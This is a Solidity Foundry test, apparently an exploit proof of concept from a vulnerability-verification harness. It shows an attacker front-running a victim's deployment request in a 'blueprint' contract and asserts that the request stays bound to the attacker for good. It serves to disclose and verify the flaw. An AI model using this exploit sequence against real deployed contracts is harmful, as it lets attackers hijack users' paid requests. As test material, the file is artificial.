// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";
import "forge-std/Test.sol";

contract Exploit_108_L14_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);

        address victim = address(0xBEEF);
        address attacker = address(0xBAD);
        address legitWorker = workerAddress;

        _setupPayment();
        _fundVictim(victim);

        bytes32 pid1 = keccak256("project1");
        bytes32 req1 = _createAgentFor(victim, pid1);

        vm.prank(legitWorker);
        bool okBefore = _probe(
            "claim",
            address(blueprint),
            abi.encodeCall(blueprint.submitDeploymentRequest, (pid1, req1))
        );
        assertTrue(okBefore, "legit claim before should succeed");

        bytes32 pid2 = keccak256("project2");
        bytes32 req2 = _createAgentFor(victim, pid2);

        vm.prank(attacker);
        blueprint.submitDeploymentRequest(pid2, req2);

        // Victim attempts to refresh/reclaim via config update; worker binding remains
        vm.prank(victim);
        blueprint.updateWorkerDeploymentConfig(address(mockToken), pid2, req2, "updatedConfig");

        // Even after a long period, no timeout reassignment exists
        vm.warp(block.timestamp + 30 days);

        vm.prank(legitWorker);
        bool okAfter = _probe(
            "claim",
            address(blueprint),
            abi.encodeCall(blueprint.submitDeploymentRequest, (pid2, req2))
        );
        assertFalse(okAfter, "legit claim after should be blocked");

        (, address boundWorker) = blueprint.requestDeploymentStatus(req2);
        assertEq(boundWorker, attacker, "request permanently bound to attacker");
    }

    function _setupPayment() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);
        blueprint.setUpdateCreateAgentTokenCost(address(mockToken), 10e18);
    }

    function _fundVictim(address victim) private {
        mockToken.mint(victim, 1000e18);
        vm.prank(victim);
        mockToken.approve(address(blueprint), type(uint256).max);
    }

    function _createAgentFor(address user, bytes32 pid) private returns (bytes32 req) {
        vm.prank(user);
        req = blueprint.createAgentWithToken(
            pid,
            "base64Proposal",
            address(0),
            "https://server",
            address(mockToken)
        );
    }
}
